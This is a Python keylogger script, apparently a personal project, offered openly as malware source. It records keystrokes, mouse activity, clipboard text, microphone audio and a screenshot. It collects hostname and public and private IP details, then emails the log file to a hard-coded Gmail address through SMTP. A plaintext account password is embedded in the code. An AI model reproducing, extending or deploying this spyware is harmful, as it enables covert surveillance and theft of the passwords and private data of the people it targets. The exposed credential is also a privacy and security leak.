# Libraries

import numpy as np

from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import smtplib

import socket
import platform

import win32clipboard

from pynput.keyboard import Key, Listener


import time
import os

from scipy.io.wavfile import write
import sounddevice as sd

import threading

from cryptography.fernet import Fernet

import getpass
from requests import get

from multiprocessing import Process, freeze_support
from PIL import ImageGrab

from pynput import mouse # Added for mouse functionality

keys_information = "log.txt"
system_information = "systeminfo.txt"
clipboard_information = "clipboard.txt"
clipboard_info_path = os.path.join("D:\\Keylogger\\Python", clipboard_information)
audio_information = "audio.wav"


file_directory = "D:\\Keylogger\\Python"
os.makedirs(file_directory, exist_ok=True)
audio_file_path = os.path.join(file_directory, "audio.wav")



microphone_time = 10


file_directory = "D:\\Keylogger\\Python"
system_info_path = os.path.join(file_directory, system_information)

email_address ="completekeyloggerproject7@gmail.com"
password = "nqee muqg ndbf dong"

toaddr = "completekeyloggerproject7@gmail.com"

file_name = "log.txt"
file_path = "D:\\Keylogger\\Python\\log.txt"
extend = "\\"


def send_email(filename, attachment_path, to_address):
    try:
        msg = MIMEMultipart()
        msg['From'] = email_address
        msg['To'] = to_address
        msg['Subject'] = "Keylogger Log File"

        body = "Attached is the log file."
        msg.attach(MIMEText(body, 'plain'))

        # Open and attach the file
        with open(attachment_path, 'rb') as attachment:
            part = MIMEBase('application', 'octet-stream')
            part.set_payload(attachment.read())
            encoders.encode_base64(part)
            part.add_header('Content-Disposition', f"attachment; filename={filename}")
            msg.attach(part)

        # Establish SMTP connection
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()  # Secure the connection
        server.login(email_address, password)
        server.sendmail(email_address, to_address, msg.as_string())
        server.quit()

        print("Email sent successfully.")

    except Exception as e:
        print(f"Error sending email: {e}")

# Send the email
send_email(file_name,file_path, toaddr)

def computer_information():
    try:
        # Ensure the directory exists
        os.makedirs(file_directory, exist_ok=True)

        with open(system_info_path, "a") as f:
            hostname = socket.gethostname()
            IPAddr = socket.gethostbyname(hostname)

            f.write(f"Hostname: {hostname}\n")
            f.write(f"Private IP: {IPAddr}\n")
            f.write(f"Processor: {platform.processor()}\n")
            f.write(f"System: {platform.system()} {platform.version()}\n")
            f.write(f"Machine: {platform.machine()}\n")

            try:
                public_ip = get("https://api.ipify.org").text
                f.write(f"Public IP Address: {public_ip}\n")
            except Exception:
                f.write("Couldn't get public IP Address (most likely max query limit reached)\n")

        print("System information logged successfully.")

    except Exception as e:
        print(f"Error writing system information: {e}")


computer_information()

def copy_clipboard():
    try:
        os.makedirs(os.path.dirname(clipboard_info_path), exist_ok=True)

        with open(clipboard_info_path, "a") as f:
            try:
                win32clipboard.OpenClipboard()
                if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                    pasted_data = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)  # No decode needed
                    f.write("\nClipboard Data:\n" + pasted_data + "\n")
                else:
                    f.write("\nClipboard Data: No text found.\n")
            except Exception as e:
                f.write(f"\nClipboard Error: {e}\n")
            finally:
                win32clipboard.CloseClipboard()

        print("Clipboard data logged successfully.")

    except Exception as e:
        print(f"Error logging clipboard data: {e}")

copy_clipboard()

def record_audio():
    try:
        fs = 44100  # Standard audio sample rate
        duration = 15  # Recording duration in seconds

        print("Recording... 🎤")
        audio_data = sd.rec(int(duration * fs), samplerate=fs, channels=2, dtype=np.int16)
        sd.wait()
        write(audio_file_path, fs, audio_data)  # Save as WAV file

        print(f"Audio saved successfully at: {audio_file_path}")

    except Exception as e:
        print(f"Error recording audio: {e}")
record_audio()




def capture_screenshot():
    filepath = os.path.join(os.getcwd(), "screenshot.png")  # Save as 'screenshot.png'
    screenshot = ImageGrab.grab()  # Capture the screen
    screenshot.save(filepath)  # Save the screenshot
    print(f"Screenshot saved: {filepath}")

capture_screenshot()

# ⏳ Timer Functionality Added Here
def reset_log():
    """Function to reset the log file every 5 minutes."""
    global file_path
    with open(file_path, "w") as f:
        f.write("New Logging Session\n")

    print("\n[Timer Reset] Log file cleared.")
    threading.Timer(300, reset_log).start()  # Reset every 5 minutes (300 sec)


reset_log()  # Start the timer

# ⏳ Timer Functionality Ends Here







count = 0
keys=()

from pynput import keyboard
import logging
from datetime import datetime

# Define log file
log_file = "log.txt"

# Configure logging to write to both file and terminal
logging.basicConfig(
    level=logging.DEBUG,
    format="%(asctime)s - %(message)s",
    handlers=[
        logging.FileHandler(log_file),  # Write logs to file
        logging.StreamHandler()         # Print logs to terminal
    ]
)

def on_press(key):
    try:
        log_message = f"Key '{key.char}' pressed"
    except AttributeError:
        log_message = f"Special Key '{key}' pressed"

    # Log message (writes to file and prints in terminal)
    logging.info(log_message)

def on_release(key):
    if key == Key.esc:
        return False

def on_move(x, y):
    logging.info(f"Mouse moved to ({x}, {y})")

def on_click(x, y, button, pressed):
    if pressed:
        logging.info(f"Mouse clicked at ({x}, {y}) with {button}")

def on_scroll(x, y, dx, dy):
    logging.info(f"Scrolled at ({x}, {y}) {'up' if dy > 0 else 'down'}")

# Start listeners
with keyboard.Listener(on_press=on_press, on_release=on_release) as key_listener, \
     mouse.Listener(on_move=on_move, on_click=on_click, on_scroll=on_scroll) as mouse_listener:
    key_listener.join()
    mouse_listener.join()

    from cryptography.fernet import Fernet
    from pynput import keyboard, mouse
    from pynput.keyboard import Key
    import logging
    import os

    # Setup logging
    log_file_path = "D:\\Keylogger\\Python\\log.txt"
    logging.basicConfig(filename=log_file_path, level=logging.DEBUG, format='%(asctime)s - %(message)s')


    # Keyboard events
    def on_press(key):
        try:
            logging.info(f"Key '{key.char}' pressed")
        except AttributeError:
            logging.info(f"Special Key '{key}' pressed")


    def on_release(key):
        if key == Key.esc:
            return False  # stop listener


    # Mouse events
    def on_move(x, y):
        logging.info(f"Mouse moved to ({x}, {y})")


    def on_click(x, y, button, pressed):
        logging.info(f"Mouse {'clicked' if pressed else 'released'} at ({x}, {y}) with {button}")


    def on_scroll(x, y, dx, dy):
        logging.info(f"Scrolled at ({x}, {y}) {'down' if dy < 0 else 'up'}")


    # Start listeners
    with keyboard.Listener(on_press=on_press, on_release=on_release) as key_listener, \
            mouse.Listener(on_move=on_move, on_click=on_click, on_scroll=on_scroll) as mouse_listener:
        key_listener.join()
        mouse_listener.join()
